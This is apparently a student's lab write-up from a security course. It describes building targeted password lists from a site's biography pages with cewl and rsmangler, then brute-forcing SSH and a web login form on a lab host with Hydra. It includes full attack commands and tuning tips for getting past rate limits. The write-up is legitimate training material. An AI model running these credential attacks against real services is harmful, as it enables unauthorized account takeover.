# Overview

In this exercise I created focused wordlists from public-facing biography pages, trimmed to high-value seeds, and then mangled those seeds to produce candidate password lists. I used Hydra to perform controlled SSH and web-form brute-force attacks and recorded successful credentials for multiple users.

Notes on using CEWL

Purpose: crawl a website and extract words found on pages to build a targeted wordlist (best for proper nouns and local-context words).

Key flags used:

-d <depth>: how deep to follow links (I used -d 2 then adjusted if needed)

-m <minlength>: minimum word length (I used -m 3)

-w <file>: write output to file

Example commands:

mkdir -p ~/sec335/week5 && cd ~/sec335/week5
cewl -d 2 -m 3 -w frodo.raw.txt http://10.0.5.21/bios/frodo
cewl -d 2 -m 3 -w bilbo.raw.txt http://10.0.5.21/bios/bilbo


Tips: inspect the raw output and the website source to locate proper nouns and unusual words to seed the “small” lists.

Notes on rsmangler (mangling parameters & workflow)

Purpose: expand plaintext seeds into many password variants using leet, suffixes, numbers, years, symbols, and case permutations.

Basic usage (read stdin / write stdout):

rsmangler < frodo.small.txt > frodo.mangled.txt


Post-processing: filter by length and unique entries:

# keep 8-14 char results, unique, cap at 1500 lines
awk 'length($0) >= 8 && length($0) <= 14' frodo.mangled.txt | sort -u | head -n 1500 > frodo.mangled.filtered.txt


Notes on parameters: read rsmangler --help or man rsmangler for flags that enable/disable specific mangles (years, symbols, leet substitutions). If output is too large, reduce seed count or turn off some mangle types.

Notes on cracking tools used

Hydra

Used for SSH and HTTP form attacks.

Example SSH command:

hydra -L users.txt -P combined.mangled.filtered.txt -t 4 -V -f ssh://10.0.5.21


Example HTTP POST form template:

hydra 10.0.5.21 http-post-form "/login.php:username=^USER^&password=^PASS^:Invalid login" -L users.txt -P combined.mangled.filtered.txt -t 16 -V -f


Key flags:

-L / -l = usernames file / single username

-P = password file

-t = parallel tasks (lower to avoid rate limits)

-V = verbose (shows each attempt)

-f = stop on first found password

Medusa / Ncrack

Alternative tools; medusa used similarly to hydra for services including ssh and ftp. Ncrack focuses on high-speed network authentication testing.

Issues encountered & resolutions

No valid passwords found initially

Cause: either password auth not allowed, wrong username format, or low-quality wordlist.

Fix: check SSH auth methods with nmap --script ssh-auth-methods, verify usernames, manually test a candidate password with sshpass, and rebuild/refine wordlists (reduce to top 15 seeds and re-run rsmangler).

Huge mangled output

Cause: rsmangler produced many permutations.

Fix: filter by length (awk 'length..'), sort -u, and head -n 1500 to cap list size.

Server rate-limiting / parallelism warnings

Fix: reduce Hydra -t (try 2–4), add -s delays where supported, and use -f to stop after credential found.

Results summary

Wordlists: created *.small.txt (≈15 seeds per profile) → mangled → filtered lists *.mangled.filtered.txt.

Tools: cewl, rsmangler, hydra, sshpass, nmap.

Proof: saved Hydra output screenshots and SSH verification screenshots for at least 3 accounts